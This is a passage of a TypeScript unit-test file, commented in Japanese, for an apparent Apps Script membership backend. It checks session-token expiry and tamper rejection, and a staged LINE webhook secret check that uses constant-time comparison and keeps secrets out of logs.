      findMemberById: (id: string) => (id === 'NZ-1' ? { memberId: id } : null),
      withScriptLock: (fn: () => unknown) => fn(),
      readMemberPoints: () => ({}),
      ensureAccountInitialized: () => undefined,
      mergeLocalClaims: () => undefined,
      readMemberCoupons: () => ({ codes: [] }),
      mergeMystery: () => ({}),
      buildAccountData: () => ({}),
    });
    return g;
  };

  it('有効なログイン証で同期すると、そこから90日の新しい証が返る(開くたびに延びる)', () => {
    const g = syncWorld();
    const first = g.createSessionToken('NZ-1');
    g.__now = T0 + 60 * DAY;
    const res = g.handleSyncAccount(first, null);
    expect(res.status).toBe('success');
    expect(Number(res.sessionToken.split('.')[1])).toBe(T0 + 150 * DAY);
    g.__now = T0 + 149 * DAY;
    expect(g.verifySessionToken(res.sessionToken)).toBe('NZ-1');
    expect(g.verifySessionToken(first)).toBeNull(); // 前の証は、前の期限のまま
  });

  it('期限切れ・改ざん・会員がいない証では、新しい証を出さない(生き返らせない)', () => {
    const g = syncWorld();
    const token = g.createSessionToken('NZ-1');
    const [id, exp, sig] = token.split('.');
    const bad = [`${id}.${Number(exp) + DAY}.${sig}`, `NZ-9.${exp}.${sig}`, g.createSessionToken('NZ-gone'), 'abc'];
    for (const t of bad) {
      const res = g.handleSyncAccount(t, null);
      expect(res.sessionToken, t).toBeUndefined();
      expect(res.status, t).toBe('error');
    }
    g.__now = T0 + 90 * DAY;
    const expired = g.handleSyncAccount(token, null);
    expect(expired.sessionToken).toBeUndefined();
  });

  it('予約の登録と取消も、期限切れは code: session で断る(アプリが、ログインの知らせを出せる)', () => {
    const g = syncWorld();
    expect(g.handleCreateReservation('abc', {}, true)).toMatchObject({ status: 'error', code: 'session' });
    expect(g.handleCancelReservation('abc', 'EQ-1', true)).toMatchObject({ status: 'error', code: 'session' });
  });

  it('これから発行するログイン証は、90日(ちょうどまで有効。1秒すぎたら無効)', () => {
    expect(vm.runInContext('SESSION_TTL_MS', gas)).toBe(90 * DAY);
    const token = gas.createSessionToken('NZ-1');
    expect(Number(token.split('.')[1])).toBe(T0 + 90 * DAY);
    at(T0 + 90 * DAY - 1000);
    expect(gas.verifySessionToken(token)).toBe('NZ-1');
    at(T0 + 90 * DAY);
    expect(gas.verifySessionToken(token)).toBeNull();
    at(T0 + 90 * DAY + 1000);
    expect(gas.verifySessionToken(token)).toBeNull();
  });

  it('30日の期限で発行ずみのログイン証は、その期限まで、そのまま有効(90日には、延びない)', () => {
    const old = legacyToken('NZ-2', T0);
    at(T0 + 20 * DAY);
    expect(gas.verifySessionToken(old)).toBe('NZ-2');
    at(T0 + 30 * DAY - 1000);
    expect(gas.verifySessionToken(old)).toBe('NZ-2');
    at(T0 + 30 * DAY + 1000);
    expect(gas.verifySessionToken(old)).toBeNull();
  });

  it('期限が切れたログイン証は、「ログインの有効期限が切れています」(code: session)で断る。ほかの会員のものとして通らない', () => {
    const token = gas.createSessionToken('NZ-1');
    at(T0 + 91 * DAY);
    // 作りものに差し替えていない、本物の authMember を使う(新しく読み込んだ世界で)
    const fresh: Gas = {
      Logger: { log: () => undefined },
      LockService: gas.LockService,
      Utilities: gas.Utilities,
      ContentService: {},
      PropertiesService: gas.PropertiesService,
    };
    vm.createContext(fresh);
    vm.runInContext(source, fresh);
    vm.runInContext('Date.now = function () { return globalThis.__now; }', fresh);
    fresh.__now = T0 + 91 * DAY;
    fresh.createJsonResponse = (d: unknown) => d;
    const res = fresh.authMember(token);
    expect(res.error).toMatchObject({ status: 'error', code: 'session', message: 'ログインの有効期限が切れています。もう一度ログインしてください。' });
    // 期限を書き換えると、署名が合わず、通らない
    const [id, , sig] = token.split('.');
    expect(gas.verifySessionToken(`${id}.${T0 + 100 * DAY}.${sig}`)).toBeNull();
  });
});

// ---- LINE の Webhook: 秘密の文字(URL の ?secret=)による確認。段階1=確かめるだけ / 段階2=合わないものを無視 ----
describe('LINE の Webhook の秘密の確認', () => {
  // 以下の値は、テスト用の架空の文字(実在の秘密ではない)
  const SECRET = 'test-only-secret-0123456789-abcdefghijklmnop';
  const WRONG = 'wrong-secret-value-for-test-xyz';
  let props: Record<string, string>;
  let cache: Record<string, string>;
  let logs: string[];
  let couponLogs: unknown[];
  let compares: Array<[string, string]>;

  beforeEach(() => {
    props = {};
    cache = { line_pending_ABC234: '1' };
    logs = [];
    couponLogs = [];
    compares = [];
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: (k: string) => props[k] ?? null }) };
    gas.CacheService = {
      getScriptCache: () => ({
        get: (k: string) => cache[k] ?? null,
        put: (k: string, v: string) => void (cache[k] = v),
        remove: (k: string) => void Reflect.deleteProperty(cache, k),
      }),
    };
    gas.Logger = { log: (m: string) => void logs.push(String(m)) };
    gas.console = { log: (m: string) => void logs.push(String(m)), error: (m: string) => void logs.push(String(m)) };
    gas.ContentService = {};
    gas.logCouponIssue = (...a: unknown[]) => void couponLogs.push(a);
    gas.handleReservationInquiry = () => undefined;
    // 比較が、safeEqual(定数時間)を通ることを見張る
    const real = vm.runInContext('safeEqual', gas) as (a: string, b: string) => boolean;
    gas.safeEqual = (a: string, b: string) => {
      compares.push([a, b]);
      return real(a, b);
    };
  });

  const event = (text: string) => ({ type: 'message', replyToken: 'r', source: { userId: 'U1' }, message: { type: 'text', text } });
  const send = (events: unknown[], secret?: string | undefined, extra: Record<string, unknown> = {}) =>
    gas.doPost({ postData: { contents: JSON.stringify({ events, ...extra }) }, parameter: secret === undefined ? {} : { secret } });
  const consumedPending = () => cache['line_pending_ABC234'] === undefined;
  const keyword = 'NIZAKI_MYSTERY_CLEAR_2026';

  describe('段階1(確かめるだけ)', () => {
    it('秘密が未設定: これまでと同じ(通す)。確認の比較もしない', () => {
      expect(send([event('ABC234')])).toEqual({ status: 'success' });
      expect(consumedPending()).toBe(true);
      expect(compares).toEqual([]);
    });

    it('設定ずみ・秘密が合う: 通す。ログに、合わない記録は残らない', () => {
      props.LINE_WEBHOOK_SECRET = SECRET;
      expect(send([event('ABC234'), event(keyword)], SECRET)).toEqual({ status: 'success' });
      expect(consumedPending()).toBe(true);
      expect(couponLogs.length).toBe(1);
      expect(logs.filter((l) => l.includes('秘密が合わない'))).toEqual([]);
    });

    it('設定ずみ・秘密が合わない・無い: 処理は通す。合わなかったことを、ログに残す', () => {
      props.LINE_WEBHOOK_SECRET = SECRET;
      expect(send([event(keyword)], WRONG)).toEqual({ status: 'success' });
      expect(send([event(keyword)])).toEqual({ status: 'success' });
      expect(couponLogs.length).toBe(2);
      expect(logs.filter((l) => l.includes('秘密が合わないリクエスト') && l.includes('確かめるだけ')).length).toBe(2);
    });
  });

  describe('段階2(LINE_WEBHOOK_ENFORCE = true)', () => {
    beforeEach(() => {
      props.LINE_WEBHOOK_SECRET = SECRET;
      props.LINE_WEBHOOK_ENFORCE = 'true';
    });

    it('秘密が合う: 通る', () => {
      expect(send([event('ABC234'), event(keyword)], SECRET)).toEqual({ status: 'success' });
      expect(consumedPending()).toBe(true);
      expect(couponLogs.length).toBe(1);
    });

    it('秘密が合わない・無い・文字でない: 処理しない(合言葉を消費しない・クーポンログに書かない)。返すのは、固定の短い文', () => {
      [WRONG, undefined, '', SECRET + 'x', SECRET.slice(0, -1), SECRET.toUpperCase()].forEach((s) => {
        expect(send([event('ABC234'), event(keyword)], s), String(s)).toEqual({ status: 'ignored' });
      });
      expect(gas.doPost({ postData: { contents: JSON.stringify({ events: [event(keyword)]}) }, parameter: { secret: 123 } })).toEqual({ status: 'ignored' });
      expect(gas.doPost({ postData: { contents: JSON.stringify({ events: [event(keyword)]}) } })).toEqual({ status: 'ignored' });
      expect(consumedPending()).toBe(false);
      expect(couponLogs).toEqual([]);
    });

    it('LINE の「検証」(events が空の配列): 秘密が合えば通る', () => {
      expect(send([], SECRET)).toEqual({ status: 'success' });
    });

    it('秘密が合わない events は、ignored(ログに、無視したと残す)', () => {
      send([event(keyword)], WRONG);
      expect(logs.some((l) => l.includes('秘密が合わないリクエスト') && l.includes('無視しました'))).toBe(true);
    });
  });

  it('比較は、定数時間の safeEqual を通る(設定した秘密と、送られた文字を比べる)', () => {
    props.LINE_WEBHOOK_SECRET = SECRET;
    send([event(keyword)], WRONG);
    expect(compares).toEqual([[SECRET, WRONG]]);
  });

  it('秘密(設定した文字・送られてきた文字)は、ログにも、応答にも、出ない', () => {
    props.LINE_WEBHOOK_SECRET = SECRET;
    props.LINE_WEBHOOK_ENFORCE = 'true';
    const out = [send([event(keyword)], WRONG), send([event(keyword)], SECRET), send([], undefined)];
    const text = logs.join('\n') + JSON.stringify(out);
    [SECRET, WRONG].forEach((w) => expect(text, w).not.toContain(w));
  });

  it('アプリからの通常の操作(action)は、秘密の確認の対象外(秘密が無くても、これまでどおり)', () => {
    props.LINE_WEBHOOK_SECRET = SECRET;
    props.LINE_WEBHOOK_ENFORCE = 'true';
    gas.handleGetDisruptions = () => ({ status: 'success', marker: 'ok' });
    expect(gas.doPost({ postData: { contents: JSON.stringify({ action: 'getDisruptions' }) }, parameter: {} })).toEqual({ status: 'success', marker: 'ok' });
    expect(gas.doPost({ postData: { contents: JSON.stringify({ action: 'getDisruptions' }) } })).toEqual({ status: 'success', marker: 'ok' });
    // events のない送信(action も events も無い)は、これまでどおり ignored
    expect(gas.doPost({ postData: { contents: JSON.stringify({ hello: 1 }) }, parameter: {} })).toEqual({ status: 'ignored' });
  });
});
